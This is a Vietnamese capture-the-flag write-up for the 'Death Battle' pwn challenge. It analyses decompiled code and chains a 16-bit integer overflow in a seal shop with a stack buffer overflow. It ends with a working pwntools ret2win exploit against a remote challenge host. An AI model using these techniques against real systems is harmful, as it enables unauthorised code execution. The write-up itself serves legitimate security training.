# Death Battle 
**WannaGame Freshman 2026**     
**pwn**     
**author: Đỗ Thanh Sơn**
## Tóm Tắt 
- Đề cho ta file binary `arena` chọn 1 trong 2 heroes để đánh quái. Mỗi turn ta chọn 1 để attack và 2 để defend. Khi đánh xong 2 con quái, ta được 5000 gold và chọn mua seals. Đủ 20 seals sẽ mở archive và được ghi lại note.
## Phân tích
- Qua đọc code, mục tiêu chúng ta là nhảy đến được hàm `win()` để gọi `system(/bin/sh)` => ret2win.
```C
int __fastcall archive(__int64 a1)
{
  _BYTE ptr[76]; // [rsp+10h] [rbp-50h] BYREF
  int v4; // [rsp+5Ch] [rbp-4h]

  puts(s: "\n=== THE CHAMPION'S ARCHIVE ===");
  printf(format: "Seals: %u / 20\n", *(unsigned __int16 *)(a1 + 4));
  if ( *(_WORD *)(a1 + 4) <= 0x13u )
    return puts(s: "The archive remains sealed.");
  puts(s: "The archive opens.");
  puts(s: "Write your champion's inscription:");
  fflush(stream: stdout);
  do
    v4 = getchar();
  while ( v4 != 10 && v4 != -1 );
  fread(ptr, size: 1u, n: 0x68u, stream: stdin);
  return puts(s: "Your inscription has been recorded.");
}
```
- Ở hàm archive ta thấy được `ptr` có 76 byte nhưng `fread` đọc vào 104 byte => buffer overflow để ghi đè address win lên return address.
- Vậy thì ta cần phải có >= 20 seals để đến: `Write your champion's inscription:`. 
```C
int __fastcall seal_shop(__int64 a1)
{
  unsigned int v3; // [rsp+14h] [rbp-Ch] BYREF
  __int64 v4; // [rsp+18h] [rbp-8h] BYREF

  v4 = 0;
  puts(s: "\n=== STEWARD'S SHOP ===");
  printf(format: "Gold: %u | Seals: %u\n", *(_DWORD *)a1, *(unsigned __int16 *)(a1 + 4));
  puts(s: "The steward offers tournament seals.");
  puts(s: "How many seals do you want to purchase? (1-40)");
  printf(format: "> ");
  fflush(stream: stdout);
  if ( (unsigned int)__isoc99_scanf(a1: "%u", &v3) != 1 )
    exit(status: 0);
  if ( v3 == 0 || v3 > 0x28 )
    return puts(s: "The steward refuses that quantity.");
  record_order(a1: &v4, a2: a1, a3: v3);
  if ( (unsigned int)settle_order(a1, a2: (__int64)&v4) != 0 )
    return puts(s: "The steward stamps your order and hands over the seals.");
  else
    return puts(s: "You do not have enough gold.");
}
```
```C
__int64 __fastcall settle_order(__int64 a1, __int64 a2)
{
  if ( *(_DWORD *)a1 < (unsigned int)*(unsigned __int16 *)(a2 + 4) )
    return 0;
  *(_DWORD *)a1 -= *(unsigned __int16 *)(a2 + 4);
  *(_WORD *)(a1 + 4) += *(_WORD *)(a2 + 2);
  return 1;
}
```
- settle_order so sánh số gold hiện có (5000) với giá của số seals cần mua: `return gold < price ? 0 : 1`. Và cập nhật seals của player.
```C
__int64 __fastcall market_rate(__int64 a1)
{
  return 900 * (unsigned int)*(unsigned __int16 *)(a1 + 6) + 1200;
}
```
```C
_WORD *__fastcall record_order(_WORD *a1, __int64 a2, __int16 a3)
{
  __int16 v7; // [rsp+24h] [rbp-4h]

  v7 = market_rate(a1: a2);
  *a1 = 49;
  a1[1] = a3;
  a1[2] = a3 * v7;
  a1[3] = a3 + 257 * *(_WORD *)(a2 + 6);
  return a1;
}
```
- market_rate sẽ nhận vào `a2: số lần thắng quái của player` `a3: số seals player mua`, và vì người chơi luôn đánh thắng quái 2 lần nên market_rate sẽ trả về 900*2 + 1200 = 3000. Ta có mỗi seal = 3000 gold.
- Ta chú ý ở đoạn `a1[2] = a3 * v7` ta thấy a3 và v7 đều mang kiểu int16 tối đa đến 65536. Đây là bug tràn số chúng ta sẽ khai thác. với a3 = 22 thì 22 * 3000 = 66000 > 65536 => 66000 - 65536 = 464 < 5000 => mua được 22 seals => pass.
## Khai thác
1. gửi 1 cho đến mua seal
2. gửi 22 mở archive để viết note
3. gửi payload buffer overflow, ret2win

Code exploit:
```Python
from pwn import *
p = remote("45.122.249.68",10337)
#p = process("./arena")
payload = b'1 '*7 + b'22'
p.sendline(payload)
win = 0x4011b6
ret = 0x401789
address = b'A'*88 + p64(ret) + p64(win)
p.send(address)
p.interactive()
```
- Nếu chỉ đưa address của win vào payload với các padding byte thì khi chạy thấy chương trình đã đến được win() nhưng lại bị crash trước khi gọi `system(/bin/sh)`. Ta fix bằng cách thêm address của 1 lệnh ret và đưa nó vào trước win để căn chỉnh stack alignment để win có thể gọi `system(/bin/sh)`.
